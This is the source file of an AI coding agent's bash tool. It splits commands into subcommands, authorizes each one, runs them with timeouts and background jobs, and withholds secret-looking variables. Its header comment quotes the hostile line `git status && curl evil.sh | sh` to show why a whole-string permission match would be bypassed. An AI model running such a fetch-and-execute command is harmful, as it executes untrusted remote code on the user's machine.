/**
 * The bash tool.
 *
 * Four layers, and the order must not change:
 *   1. Split — break `a && b | c` into independent subcommands (scan.ts)
 *   2. Authorize — each subcommand goes through the gatekeeper; if any one is refused,
 *      the whole thing fails
 *   3. Execute — separate process group + race (exit / abort / timeout)
 *   4. Wrap up — kill the process tree, or take over what the command left running, and
 *      truncate the output and spill it to disk
 *
 * ⚠ Step 1 cannot be skipped. Matching the whole command string once is as good as no
 *   gatekeeper: `git status && curl evil.sh | sh` would be let straight through by a
 *   `git *` rule.
 *
 * ★ The call ends when the shell ends, not when its output closes. `server & sleep 1; curl …`
 *   had its answer after a second and then sat there until the timeout, because the server
 *   still held the output; and then the model read that it "was killed", which was false.
 */
import { shellFor } from "../security/shell.ts"
import { authorizePath } from "../fs/guard.ts"
import { z } from "zod"
import { spawn } from "node:child_process"
import { statSync } from "node:fs"
import { relative, resolve } from "node:path"
import { resolveShell } from "../env/shell.ts"
import { looksSecret, saysSecret } from "../env/whitelist.ts"
import { readShell, type ShellView } from "../permission/shell.ts"
import { uiText } from "../i18n/index.ts"
import { streamDecoder } from "../util/decode.ts"
import { adopt, start as startBackgroundJob, type StartInput } from "./bash/jobs.ts"
import { groupAlive, killGroup, type KillOutcome } from "./bash/kill.ts"
import { cleanOutput, OutputCollector } from "./bash/output.ts"
import { describePipe, parsePipeStatus, STATUS_FD, withPipeStatus } from "./bash/pipe.ts"
import { scan } from "./bash/scan.ts"
import { callHint, isDeclared } from "./hint.ts"
import { limitsOf } from "./present.ts"
import type { AskInput, ToolContext, ToolDef, ToolResult, ToolSetup } from "./types.ts"

const DEFAULT_TIMEOUT = 120
/**
 * Upper bound on a foreground command, in seconds. Not a technical limit: anything longer
 * belongs in `background: true`, because while a foreground command runs the whole agent is
 * stopped.
 *
 * ⚠ There must be one, though. `setTimeout` takes a 32-bit number of milliseconds, and past
 *   it Node and Bun **raise no error** but wait 1 ms: a command with a very long timeout
 *   "timed out" at once.
 */
const MAX_TIMEOUT = 1_800

/** From here on a number is milliseconds. An hour in seconds is still below it: 3600 */
const MILLISECONDS_FROM = 10_000

/**
 * What the model sent, as milliseconds. The unit is seconds: `timeout: 30` used to end a
 * command after 30 ms. Many models learned a tool that takes milliseconds, so a number too
 * large for seconds is read as those. 0 means nothing sensible, so it is the default.
 */
export function timeoutMs(value: number | undefined): number {
  if (value === undefined || !(value > 0)) return DEFAULT_TIMEOUT * 1000
  return Math.min(value >= MILLISECONDS_FROM ? value : value * 1000, MAX_TIMEOUT * 1000)
}

/** ⚠ With what alfa made of the number: a second try with a larger one ended just as soon */
export function timeoutNote(requested: number | undefined, how: string): string {
  const seconds = timeoutMs(requested) / 1000
  const misread = (requested ?? 0) >= MILLISECONDS_FROM ? ` ${requested} was read as milliseconds; the unit is seconds.` : ""
  const next = seconds === MAX_TIMEOUT ? "No command may take longer. If it needs more time, or if it is a server or a watcher, set background to true."
    : "If it needs more time, set timeout. If it is a server or a watcher, set background to true."
  return `[Timed out after ${seconds} s and ${how}. Above is what it printed so far.${misread} ${next}]`
}

const Parameters = z.object({
  command: z.string().describe("The command line"),
  timeout: z.number().min(0).optional().describe(`Seconds before the command is stopped. Default ${DEFAULT_TIMEOUT}, at most ${MAX_TIMEOUT}.`),
  workdir: z.string().optional().describe("Folder to run in, if not the workspace"),
  background: z.boolean().optional().describe("true returns at once and keeps the command running as a job"),
})

type Args = z.infer<typeof Parameters>

/** What to know about this machine's shell. In front: a restriction read after the examples comes too late */
function shellNote(): string {
  const shell = resolveShell()
  // Only we know this, because we chose the shell. A model saw `taskkill /F /PID 1234` fail
  // for a reason that had nothing to do with what it wrote, and tried one rewording after another
  if (process.platform === "win32") {
    return `This is git-bash on Windows. It turns an argument that starts with a slash into a path, so \`taskkill /F /PID 1234\` fails. Put \`MSYS_NO_PATHCONV=1\` in front of a command with such arguments. Write paths with forward slashes or in quotes, and /dev/null, never nul. Of a pipe only the last command's exit code is reported: put \`set -o pipefail;\` in front when it counts. To stop something you started in the background, use ${callHint("job")}.\n\n`
  }
  // ★ The tool is called bash, and the model writes for one. Short, because the list for a small window has these too
  if (shell.label === "zsh") return "This is zsh: quote * and ?, $x stays one word, no == in [ ], status and path are taken.\n\n"
  if (process.platform === "darwin" && shell.file === "/bin/bash") return "This bash is 3.2: no mapfile, declare -A or ${x^^}.\n\n"
  return ""
}

/** Those this model has: with apply_patch it has neither edit nor write */
function fileTools(): string {
  const names = ["read", "grep", "glob", ...(isDeclared("edit") ? ["edit", "write"] : ["apply_patch"])].filter(isDeclared)
  return names.length > 1 ? `${names.slice(0, -1).join(", ")} and ${names.at(-1)}` : names[0] ?? "the file tools"
}

/**
 * For PowerShell and cmd. ★ A text of its own: a note in front of the usual one said that there is
 * no grep, and behind it still stood `git log | grep`, `&&`, which Windows PowerShell doesn't
 * know, and that plain lines run without waiting. There none does.
 */
const WITHOUT_POSIX = (shell: string) => `Runs a command in ${shell} on Windows and returns its output and exit code.

- Use it to run things: tests, builds, git, package managers, programs. For files use ${fileTools()}. For a web page use webfetch.
- This machine has no POSIX shell, so \`&&\`, head, tail, wc, sed, awk and grep may not exist. In PowerShell there are Select-Object -First, Measure-Object -Line and Select-String. Quote paths with spaces.
- The user may have to approve each command, and where nobody can, none runs. Keep it short and give it a single purpose.
- Every call starts in the workspace folder; a change of folder and variables do not carry over to the next call.
- Of a long output only the end comes back. The rest is in a file whose path you get: search that file with grep instead of running the command again.
- There is no terminal and nobody to type. A program that asks for something fails or waits, so pass its option for that (\`-y\`, \`--no-edit\`).
- Set \`background: true\` for a server, a watcher or anything longer than the timeout. You get a job name at once, a message when it ends, and the \`job\` tool reads and stops it.

Git for Windows would give this session a real bash.`
const COMPACT_WITHOUT_POSIX = (shell: string) => `Runs a command in ${shell} on Windows: tests, builds, git, package managers. For files use read, edit, grep and glob. There is no POSIX shell, so do without &&, head and grep, and make one call for each step. Every call starts in the project folder. You get the end of a long output and the path of the full log. Nobody can type into the command, so pass options such as -y.`

const description = () => `Runs a shell command and returns its output and exit code.

- Use it to run things: tests, builds, git, package managers, programs. For files use ${fileTools()} instead of cat, sed or a heredoc, because they keep track of what you have read and show the user a diff. For a web page use webfetch.
- Every call starts in the workspace folder; \`cd\` and variables do not carry over to the next call. Join steps that belong together with \`&&\`.
- Ask for the answer, not for everything: \`git log --oneline -20 | grep -i migration\`, \`git diff --stat\`.${resolveShell().detached ? " The result gives the exit code of every part of a pipe, so look at the one that counts." : ""} Do not hide error output.
- Of a long output only the end comes back. The rest is in a file whose path you get: search that file with grep instead of running the command again.
- A plain line that only looks runs without waiting for the user: \`ls\`, \`cat\`, \`grep\`, \`git log\` and the like, joined by \`|\` or \`&&\`. Loops, variables, \`$(…)\`, awk and xargs may need an approval even when they only look, so do without them where a plain line or a file tool will do.
- There is no terminal and nobody to type. A program that asks for something fails or waits, so pass its option for that (\`-y\`, \`--no-edit\`).
- Set \`background: true\` for a server, a watcher or anything longer than the timeout. You get a job name at once, a message when it ends, and the \`job\` tool reads and stops it. Do not start such a program with \`&\` or \`nohup\`.`

const COMPACT_DESCRIPTION =
  "Runs a shell command: tests, builds, git, package managers. For files use read, edit, grep and glob. Every call starts in the project folder, so join steps with &&. You get the end of a long output and the path of the full log. Nobody can type into the command, so pass options such as -y."

/** From this window on, a folder to run in is worth its place in the list of arguments */
const WORKDIR_FROM = 128_000

function compactParameters(setup?: ToolSetup) {
  const { context } = limitsOf(setup ?? {})
  return z.object({
    command: z.string(),
    timeout: z.number().optional().describe(`Seconds. Default ${DEFAULT_TIMEOUT}, at most ${MAX_TIMEOUT}.`),
    ...(context >= WORKDIR_FROM ? { workdir: z.string().optional().describe("Folder to run in") } : {}),
    background: z.boolean().optional().describe(`true for a server, a watcher or a long build: returns a job name at once. Read or stop it with ${callHint("job").replaceAll("`", "")}.`),
  })
}

/**
 * Start a background job and reply at once.
 *
 * ★ The path where it exits on the spot must be **reported truthfully as a failure**, not
 *   as "job started". `npm run dvv` (one letter mistyped) dies with exit 1 within 50ms —
 *   report it as started and the model happily goes off to do other things, only to come
 *   back five minutes later, ask, and find it never came up, while the error message was
 *   right there from the first second.
 */
async function startJob(input: StartInput, ctx: ToolContext): Promise<ToolResult> {
  const hint = callHint("job")
  const result = await startBackgroundJob({ ...input, hint })
  const { id } = result.job, body = cleanOutput(result.output).trim()

  if (result.kind === "exited") {
    const how = result.job.signal ? `was killed by ${result.job.signal}` : `ended at once with exit code ${result.job.exit ?? "?"}`
    return {
      output: `The command ${how}, so nothing is running in the background.\n\n${body || "(no output)"}\n\nCorrect the command, or run it without background if it was meant to end.`,
      title: input.command,
      metadata: { truncated: false, job: id, exit: result.job.exit ?? null, background: true, alive: false },
    }
  }

  return {
    output: [
      ...(body ? [body, ""] : []),
      `Started background job ${id}. Read its output with ${hint}, action output, id ${id}, wait 10. Stop it with action kill when you no longer need it.`,
    ].join("\n"),
    title: `${id} · ${input.command}`,
    metadata: { truncated: false, job: id, background: true, alive: true, ...(result.job.outputPath ? { outputPath: result.job.outputPath } : {}) },
  }
}

/** How long the output may still arrive after the shell has ended, and stragglers may still end */
const EXIT_GRACE_MS = 300
/** A process outside our group can hold the output open; as long as it keeps coming, up to this */
const DRAIN_LIMIT_MS = 3_000

type Outcome =
  | { kind: "exit"; code: number | null; signal: NodeJS.Signals | null }
  | { kind: "failed" }
  | { kind: "abort" }
  | { kind: "timeout" }

export const BashTool: ToolDef<Args> = {
  id: "bash", // Hard-coded: the permission-rule key; renaming it voids every rule the user saved.
  outputSource: "command",
  keep: "end",
  description: () => { const { posix, label } = resolveShell(); return posix ? shellNote() + description() : WITHOUT_POSIX(label) },
  parameters: Parameters,
  compact: { description: () => { const { posix, label } = resolveShell(); return posix ? shellNote() + COMPACT_DESCRIPTION : COMPACT_WITHOUT_POSIX(label) }, parameters: compactParameters },
  compactFrom: 32_000,

  async execute(args, ctx) {
    if (!args.command.trim()) throw new Error("command is required")

    // Which shell the command runs in decides two things below: whether the split can be
    // trusted (only under POSIX), and how processes are started and killed. So it has to
    // be settled before authorization
    const { posix } = resolveShell()

    // Where the command runs. `rm -rf build` executed in one directory or another is two
    // entirely different things
    const workdir = ctx.access ? await authorizePath(args.workdir ?? ctx.cwd, ctx, "read") : resolve(ctx.cwd, args.workdir ?? "")
    // Otherwise the system says that there is no /bin/bash
    if (!statSync(workdir, { throwIfNoEntry: false })?.isDirectory()) throw new Error(`Nothing ran: there is no folder ${args.workdir ?? workdir}. ${args.workdir ? "Look for the right one with glob, or leave workdir out to run in the workspace." : "The workspace is gone, so tell the user."}`)

    // ── 1. Split ──
    const scanned = scan(args.command)
    let read: ShellView | undefined
    const view: NonNullable<AskInput["shell"]> = (mayRead = ctx.mayRead) => (read = readShell(args.command, workdir, ctx.root, { posix, mayRead }))

    // ── 2. Authorize: one pattern per subcommand ──
    // When the parse can't be trusted (fail closed), fall back to the whole raw text and
    // forbid always
    const patterns = scanned.parseOk && scanned.segments.length > 0
      ? scanned.segments.map((s) => s.raw)
      : [args.command.trim()]
    await ctx.ask({
      permission: "bash",
      patterns,
      shell: view,
      metadata: {
        command: args.command,
        segments: patterns,
        reasons: scanned.reasons,
        parseOk: scanned.parseOk,
        // ★ Under PowerShell or cmd the splitter can't be trusted: what it splits by POSIX
        //   rules may be **a different command**. The gate asks each time then and stores nothing
        shellPosix: posix,
        /**
         * Absolute path. The gate resolves the files a command names against it
         * (permission/shell.ts), and the approval card shows it
         */
        workdir,
        /**
         * The copy shown to people. **Omitted when it equals the repo root** — that is
         * the vast majority of cases, and topping every command with an "in: <repo root>"
         * line is pure noise. It's only worth a line when running somewhere else, and
         * that is exactly when it most needs to be seen.
         */
        ...(workdir === ctx.root ? {} : { workdirLabel: relative(ctx.root, workdir) || workdir }),
      },
    })

    if (ctx.abortSignal.aborted) throw new Error("Command aborted before execution")

    // ── 3. Execute ──
    const timeout = timeoutMs(args.timeout)
    const cwd = workdir
    // ★ A line may only look and still be asked about, because of the files it shows. Whoever said
    // yes to those said nothing about what git may start here
    const harmless = (read ?? view()).harmless ?? readShell(args.command, workdir, ctx.root, { posix, mayRead: null }).harmless
    const { shell, dropped } = shellFor({ cwd, root: ctx.root, harmless: harmless !== undefined }, ctx.access)

    // Background: authorization went down **the same** path above (same rule table, same
    // prompt); here we just hand the process over to the job table instead of standing
    // there waiting for it. See bash/jobs.ts
    if (args.background === true) {
      // owner travels along: a process a subagent starts is booked under it, otherwise
      // its start and end would be reported into the main conversation the user is
      // reading (see JobSnapshot.owner in tool/background.ts)
      return startJob({ command: args.command, workdir: cwd, shell, env: shell.env, ...(ctx.owner ? { owner: ctx.owner } : {}) }, ctx)
    }

    const collector = new OutputCollector(ctx.callID, limitsOf(ctx).bash)
    const started = Date.now()
    const withStatus = scanned.parseOk ? withPipeStatus(args.command, scanned.segments, shell) : undefined

    const proc = spawn(shell.file, shell.argsFor(withStatus ?? args.command), {
      cwd,
      env: shell.env,
      stdio: ["ignore", "pipe", "pipe", ...(withStatus ? ["pipe" as const] : [])],
      // Separate process group — without it the process tree can't be killed cleanly.
      // Off on Windows: there detached means "open a console window of its own", and the
      // process tree is cleaned up by taskkill /T (see kill.ts)
      detached: shell.detached,
      // Without it, GUI child processes flash a black box on the user's screen
      windowsHide: true,
    })

    // Where output goes: into this result, and later, if the command left something
    // running, to the job that takes it over
    let receive = (text: string) => {
      collector.push(text)
      ctx.onProgress(collector.livePreview())
    }
    let lastOutput = started
    // ★ **One decoder per stream**. Share one and a multibyte character split in two by
    //   the pipe corrupts the other stream's content along with it — see util/decode.ts
    //   for why
    const pump = (decode: (chunk: Buffer | string) => string) => (chunk: Buffer) => {
      lastOutput = Date.now()
      receive(decode(chunk))
    }
    proc.stdout?.on("data", pump(streamDecoder()))
    proc.stderr?.on("data", pump(streamDecoder()))
    let status = ""
    const statusStream = withStatus ? (proc.stdio[STATUS_FD] as NodeJS.ReadableStream | null | undefined) : undefined
    const statusRead = new Promise<void>((resolve) => {
      if (!statusStream) return resolve()
      statusStream.on("data", (chunk) => { status += chunk; if (status.includes("\n")) resolve() })
      statusStream.on("error", () => resolve())
      statusStream.on("end", () => resolve())
    })
    let closed = false
    const outputClosed = new Promise<void>((resolve) => proc.once("close", () => { closed = true; resolve() }))

    const outcome = await new Promise<Outcome>((resolve) => {
      let settled = false
      const done = (value: Outcome) => {
        if (settled) return
        settled = true
        clearTimeout(timer)
        ctx.abortSignal.removeEventListener("abort", onAbort)
        resolve(value)
      }
      const onAbort = () => done({ kind: "abort" })
      const timer = setTimeout(() => done({ kind: "timeout" }), timeout)
      proc.once("exit", (code, signal) => done({ kind: "exit", code, signal }))
      // A spawn failure may leave no stderr; the reason carried by the event must be kept.
      proc.once("error", (error: Error) => { collector.push(`Could not start: ${error.message}\n`); done({ kind: "failed" }) })
      if (ctx.abortSignal.aborted) onAbort()
      else ctx.abortSignal.addEventListener("abort", onAbort, { once: true })
    })
    const elapsed = Date.now() - started

    // ── 4. Wrap up ──
    // For a command stopped midway, what it printed before is still valuable to the model.
    let killed: KillOutcome | undefined
    let left: "none" | "job" | "outside" = "none"
    let job: string | undefined
    if (outcome.kind === "abort" || outcome.kind === "timeout") {
      killed = await killGroup(proc)
      await Promise.race([outputClosed, Bun.sleep(EXIT_GRACE_MS)])
    } else if (outcome.kind === "exit") {
      // What was printed last may still be on its way
      await Promise.race([outputClosed, Bun.sleep(EXIT_GRACE_MS)])
      const group = () => shell.detached && proc.pid !== undefined && groupAlive(proc.pid)
      while (group() && Date.now() - started - elapsed < EXIT_GRACE_MS) await Bun.sleep(30)
      if (group()) left = "job"
      else {
        while (!closed && Date.now() - lastOutput < EXIT_GRACE_MS && Date.now() - started - elapsed < DRAIN_LIMIT_MS) await Promise.race([outputClosed, Bun.sleep(50)])
        if (!closed) left = "outside"
      }
    }
    if (left === "job") {
      const taken = adopt({ command: args.command, workdir: cwd, ...(ctx.owner ? { owner: ctx.owner } : {}), proc })
      job = taken.job.id
      receive = taken.push
    } else {
      receive = () => {}
      // Whoever still holds the output must not keep this program from ending
      for (const stream of [proc.stdout, proc.stderr]) (stream as { unref?(): void } | null)?.unref?.()
    }
    if (statusStream) {
      if (outcome.kind === "exit") await Promise.race([statusRead, Bun.sleep(EXIT_GRACE_MS)])
      ;(statusStream as unknown as { destroy(): void }).destroy()
    }
    const result = await collector.finish()

    const text = result.output.trim(), shown = result.body.trim()
    const took = `${(elapsed / 1000).toFixed(1)} s`
    const exitCode = outcome.kind === "exit" ? outcome.code : null
    const pipeline = parsePipeStatus(status)
    const failed = exitCode !== 0
    const notes: string[] = []
    if (outcome.kind === "timeout") {
      const how = killed?.stopped ? `was stopped${killed.detail ? ` (${killed.detail})` : ""}` : `could not be stopped (${killed?.detail ?? "no reason known"})`
      notes.push(timeoutNote(args.timeout, how))
    }
    if (outcome.kind === "abort") notes.push(`[The user stopped this command. Part of its work may be done.${killed?.stopped ? (killed.detail ? ` It was stopped (${killed.detail}).` : "") : ` It could not be ended: ${killed?.detail ?? "no reason known"}.`}]`)
    if (job) notes.push(`[A process that this command started is still running. It is now background job ${job}: read or stop it with ${callHint("job")}.]`)
    if (left === "outside") notes.push("[A process that this command started is still running outside alfa's reach, so it can't be read or stopped here. Start a server with background set to true.]")
    if (failed && outcome.kind === "exit") {
      const secrets = keptBack(dropped, `${args.command}\n${text}`)
      if (secrets.length > 0) notes.push(`[Not passed to the command, because they look like secrets: ${secrets.slice(0, 8).join(", ")}${secrets.length > 8 ? ` and ${secrets.length - 8} more` : ""}]`)
    }
    if (outcome.kind === "failed") notes.push("[It did not run.]")
    if (outcome.kind === "exit") {
      const parts = describePipe(pipeline, args.command, scanned.segments)
      notes.push(outcome.signal ? `[killed by ${outcome.signal}, ${took}]` : parts ? `[exit codes: ${parts}; ${took}]` : `[exit code ${exitCode}, ${took}]`)
    }

    const ending = outcome.kind === "abort" ? uiText("Command cancelled.", "命令已取消。", "コマンドを中止しました。")
      : outcome.kind === "timeout" ? uiText(`Command timed out after ${timeout / 1000}s.`, `命令超过 ${timeout / 1000} 秒，已停止。`, `コマンドは ${timeout / 1000} 秒でタイムアウトしました。`)
      : outcome.kind === "exit" && outcome.signal ? uiText(`Killed by signal ${outcome.signal}.`, `被信号 ${outcome.signal} 终止。`, `シグナル ${outcome.signal} で終了しました。`) : ""
    return {
      output: [text || "(no output)", ...notes].join("\n"),
      title: args.command.length > 80 ? args.command.slice(0, 79) + "…" : args.command,
      metadata: {
        displayOutput: [ending, shown || uiText("(no output)", "（没有输出）", "（出力なし）")].filter(Boolean).join("\n"),
        truncated: result.truncated,
        exit: exitCode,
        ...(pipeline.length > 0 ? { pipeline } : {}),
        duration: elapsed,
        outputPath: result.outputPath,
        aborted: outcome.kind === "abort",
        timedOut: outcome.kind === "timeout",
        ...(job ? { job } : {}),
      },
    }
  },
}

/**
 * Which variables a failed command may have missed. Under every failure, on a machine with a
 * few tokens set, the list would only suggest a wrong cause; so only if the command or its
 * output is about one of them, or about signing in at all.
 */
function keptBack(dropped: readonly string[], text: string): string[] {
  // Those that are secrets for certain first: only a few are named, and a CI runner has forty GITHUB_*
  const secrets = dropped.filter(looksSecret).sort((a, b) => Number(saysSecret(b)) - Number(saysSecret(a)))
  const named = secrets.filter((name) => text.includes(name))
  return named.length > 0 ? named : /\b(?:40[13]|unauthori[sz]ed|forbidden|credentials?|api[ _-]?key|token|not logged in|authenticat\w*)\b/i.test(text) ? secrets : []
}
